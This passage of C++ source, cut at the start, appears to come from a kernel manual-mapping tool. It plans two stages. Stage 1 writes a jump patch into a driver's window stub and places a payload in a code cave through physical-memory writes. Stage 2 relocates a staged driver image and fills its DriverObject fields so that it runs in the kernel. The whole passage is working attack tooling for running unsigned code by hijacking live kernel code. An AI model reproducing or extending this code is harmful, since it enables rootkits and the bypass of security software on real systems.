                       kWindowBytes) != 0)
            {
                diag = "stage1: window bytes differ from the pinned opscan "
                       "stream - different ioManager build; refusing";
                return false;
            }
        }

        // ---- payload host: a ledger gap cave, or a CLEAN handler-body
        //      host whose ENTRY is in the caller's policy list -----------
        const uint64_t moduleBase = stubVa - kWindowStubRva;
        const uint32_t caveRva = payload.caveRva;
        const CaveLedger::Cave* cave = nullptr;
        for (const CaveLedger::Cave& c : ledger.caves)
        {
            if (caveRva >= c.rva && caveRva < c.rva + c.byteCount)
            {
                cave = &c;
                break;
            }
        }
        const CaveLedger::Host* host = nullptr;
        if (!cave)
        {
            // policy containment + TRANSITIVE DEADNESS: the opscan RVA is a
            // CASE TARGET that may sit inside a function extent beginning
            // earlier; the payload must start at or after the case entry;
            // and every foreign mid-branch into the host must itself come
            // from inside a policy host (the word-op family's shared tails
            // are exactly that - dead via dead code). A foreign source in
            // LIVE code keeps the host refused.
            auto inPolicyHost = [&](uint32_t rva) -> bool
            {
                for (size_t i = 0; i < allowedHostCount; ++i)
                {
                    // the policy RVA names a case target; find the ledger
                    // host containing it
                    for (const CaveLedger::Host& h : ledger.hosts)
                    {
                        if (allowedHosts[i] >= h.begin &&
                            allowedHosts[i] < h.end &&
                            rva >= h.begin && rva < h.end)
                            return true;
                    }
                }
                return false;
            };
            for (const CaveLedger::Host& h : ledger.hosts)
            {
                if (h.relocDirty || h.foreignOverflow)
                    continue;
                if (caveRva != 0 &&
                    (caveRva < h.begin || caveRva >= h.end))
                    continue;
                if (caveRva != 0 && !inPolicyHost(caveRva))
                    continue;
                if (caveRva == 0 && !inPolicyHost(h.begin))
                    continue; // auto-pick: the host itself must be
                              // policy-listed (0x1608 = the LIVE per-packet
                              // executor is the largest host - never usable)
                bool foreignDead = true;
                for (uint32_t f = 0; f < h.foreignCount; ++f)
                {
                    if (!inPolicyHost(h.foreign[f]))
                    {
                        foreignDead = false;
                        break;
                    }
                }
                if (!foreignDead)
                    continue;
                if (host == nullptr || (h.end - h.begin) > (host->end - host->begin))
                    host = &h;
            }
            if (!host)
            {
                diag = "stage1: caveRva not inside any ledger cave or "
                       "policy-dead host";
                return false;
            }
        }
        // effective host RVA (auto-pick starts at the extent's begin)
        const uint32_t caveRvaEff =
            cave ? caveRva : (caveRva ? caveRva : host->begin);
        // the extent end governing the payload-fit gate:
        const uint32_t extentEnd =
            cave ? (cave->rva + cave->byteCount) : host->end;
        const uint64_t caveVa = moduleBase + caveRvaEff;

        // ---- assemble the payload (needs caveVa for the external rels) ---
        uint32_t codeBytes = 0;
        if (!AssemblePayload(payload, caveVa, out.payloadBytes, codeBytes, diag))
            return false;

        // ---- page-fit gates ----------------------------------------------
        if ((caveRvaEff & 0xFFF) + out.payloadBytes.size() > 0x1000)
        {
            diag = "stage1: payload does not fit the host's page";
            return false;
        }
        if (caveRvaEff + out.payloadBytes.size() > extentEnd)
        {
            diag = "stage1: payload exceeds the ledger host extent";
            return false;
        }

        // ---- window patch: E9 rel32 -> cave ------------------------------
        const int64_t windowRel = int64_t(caveVa) - int64_t(stubVa + 5);
        if (windowRel < INT32_MIN || windowRel > INT32_MAX)
        {
            diag = "stage1: window->cave rel32 out of range";
            return false;
        }
        out.windowPatch = {0xE9, 0, 0, 0, 0};
        const uint32_t wr = uint32_t(windowRel);
        out.windowPatch[1] = uint8_t(wr & 0xFF);
        out.windowPatch[2] = uint8_t((wr >> 8) & 0xFF);
        out.windowPatch[3] = uint8_t((wr >> 16) & 0xFF);
        out.windowPatch[4] = uint8_t((wr >> 24) & 0xFF);

        // ---- op3 rows: patch + restore ------------------------------------
        // FULL 64-bit PAs: the u32 form truncated high-zone pages
        // (stubPfn 0x50D616 -> PA 0xD61634C) and the patch "verified"
        // against the WRONG pages while the image ran its original
        // code (fire1 = the old handler's stack garbage)
        const uint64_t stubPa = uint64_t(stubPagePfn) << 12;
        const uint64_t cavePa = uint64_t(cavePagePfn) << 12;
        const uint32_t stubOff = kWindowStubRva & 0xFFF;
        const uint32_t caveOff = caveRvaEff & 0xFFF;
        for (size_t i = 0; i < out.windowPatch.size(); ++i)
        {
            StagingOp op{};
            op.kind = StagingOpKind::Write;
            op.mode = MemMode::Write;
            op.pa = stubPa + stubOff + uint32_t(i);
            op.layoutRva = kWindowStubRva + uint32_t(i);
            op.value = out.windowPatch[i];
            out.patchOps.push_back(op);

            StagingOp restore = op;
            restore.value = kWindowOriginal[i];
            out.restoreOps.push_back(restore);
        }
        for (size_t i = 0; i < out.payloadBytes.size(); ++i)
        {
            StagingOp op{};
            op.kind = StagingOpKind::Write;
            op.mode = MemMode::Write;
            op.pa = cavePa + caveOff + uint32_t(i);
            op.layoutRva = caveRvaEff + uint32_t(i);
            op.value = out.payloadBytes[i];
            out.patchOps.push_back(op);

            StagingOp restore = op;
            restore.value =
                fileBytes[img.RawAt(caveRvaEff + uint32_t(i))];
            out.restoreOps.push_back(restore);
        }

        out.caveRva = caveRvaEff;
        out.codeBytes = codeBytes;
        out.stubVa = stubVa;
        out.caveVa = caveVa;
        out.windowRel32 = windowRel;

        diag.clear();
        return true;
    }

    // ---- PlanStage2 ---------------------------------------------------------
    bool ExecPrime::PlanStage2(const std::vector<uint8_t>& fileBytes,
                               uint64_t contigBase,
                               const StagingContent& committed,
                               const std::vector<StagingPage>& pages,
                               Stage2Plan& out, std::string& diag)
    {
        out = Stage2Plan{};
        if (contigBase == 0)
        {
            diag = "stage2: contigBase zero (fire1 never reported)";
            return false;
        }
        if (committed.bytes.empty() || committed.pageCount == 0 ||
            committed.imageSize == 0)
        {
            diag = "stage2: committed staging empty";
            return false;
        }
        if (pages.size() != committed.pageCount ||
            committed.bytes.size() != size_t(committed.pageCount) * kStagingPage)
        {
            diag = "stage2: pages/pageCount mismatch";
            return false;
        }

        Img img;
        if (!img.Load(fileBytes, diag))
            return false;
        if (contigBase == img.nth.OptionalHeader.ImageBase)
        {
            diag = "stage2: contigBase equals the preferred base "
                   "(delta would be zero - fire1 misreport)";
            return false;
        }

        // relocation delta at A on a FRESH file-layout clone, then the
        // loaded-layout re-materialization:
        std::vector<uint8_t> clone = fileBytes;
        RelocStats stats{};
        if (!Relocator::Apply(clone.data(), clone.size(), contigBase, stats))
        {
            diag = "stage2: relocation apply refused (structural)";
            return false;
        }
        std::vector<uint8_t> loaded;
        if (!StagingData::MapLoadedLayout(clone.data(), clone.size(),
                                          committed.imageSize, loaded, diag))
        {
            return false;
        }
        if (loaded.size() != committed.imageSize)
        {
            diag = "stage2: loaded layout size mismatch";
            return false;
        }

        // content1 = committed copy; image region re-materialized at A:
        std::vector<uint8_t> content1 = committed.bytes;
        memcpy(content1.data(), loaded.data(), committed.imageSize);

        // IAT THUNK GUARD (fire #11, live-banked): the image's reloc
        // directory covers the IAT slots, but their [4b]-resolved values
        // are ABSOLUTE kernel VAs - independent of where OUR image loads.
        // The delta above already re-stamped them via the clone's relocs;
        // restore the committed (resolved) values so the entry's import
        // calls keep hitting the real kernel functions.
        {
            const ImportAuditResult iaThunk =
                ImportAudit::Run(fileBytes.data(), fileBytes.size());
            if (iaThunk.ok)
            {
                for (const auto& item : iaThunk.items)
                {
                    if (item.thunkRva == 0 ||
                        item.thunkRva + 8 > content1.size() ||
                        item.thunkRva + 8 > committed.bytes.size())
                        continue;
                    memcpy(content1.data() + item.thunkRva,
                           committed.bytes.data() + item.thunkRva, 8);
                }
            }
        }

        // runtime-fill stamps (the one auditable list StagingData records):
        for (const RuntimeFillSlot& slot : committed.runtimeFills)
        {
            if (slot.len != 8)
            {
                diag = std::string("stage2: fill slot len != 8: ") + slot.what;
                return false;
            }
            uint64_t value = 0;
            if (strcmp(slot.what, "DriverStart (staged image kernel VA)") == 0)
                value = contigBase;
            else if (strcmp(slot.what,
                            "DriverName.Buffer (staged name kernel VA)") == 0)
                value = contigBase + committed.drNameBufRva;
            else if (strcmp(slot.what,
                            "DriverName shadow Buffer (same VA)") == 0)
                value = contigBase + committed.drNameBufRva;
            else if (strcmp(slot.what, "DriverInit (entry kernel VA)") == 0)
                value = contigBase + committed.entryRva;
            else if (strcmp(slot.what,
                            "RegistryPath.Buffer (staged path kernel VA)") == 0)
                value = contigBase + committed.regPathBufRva;
            else
            {
                diag = std::string("stage2: unknown fill slot ") + slot.what;
                return false;
            }
            if (slot.rva + 8 > content1.size())
            {
                diag = "stage2: fill slot outside the staged layout";
                return false;
            }
            for (int i = 8; i-- > 0;)
                content1[slot.rva + i] = uint8_t((value >> (8 * i)) & 0xFF);
        }

        // byte-diff -> rows (applied via the user views; PA-free since the
        // u64 wire widening - the staged pages need no kernel-side access):
        for (uint32_t pg = 0; pg < committed.pageCount; ++pg)
        {
            for (uint32_t j = 0; j < kStagingPage; ++j)
            {
                const uint32_t rva = pg * kStagingPage + j;
                const uint8_t before = committed.bytes[rva];
                const uint8_t after = content1[rva];
                if (before == after)
                    continue;
                StagingOp w{};
                w.kind = StagingOpKind::Write;
                w.mode = MemMode::Write;
                w.pa = 0; // PA-free: the views channel carries layoutRva
                w.layoutRva = rva;
                w.value = after;
                out.writeOps.push_back(w);
                StagingOp r = w;
                r.kind = StagingOpKind::Verify;
                r.mode = MemMode::Read;
                out.readOps.push_back(r);
            }
        }

        out.contigBase = contigBase;
        out.delta = int64_t(contigBase - img.nth.OptionalHeader.ImageBase);

        diag.clear();
        return true;
    }
} // namespace dl
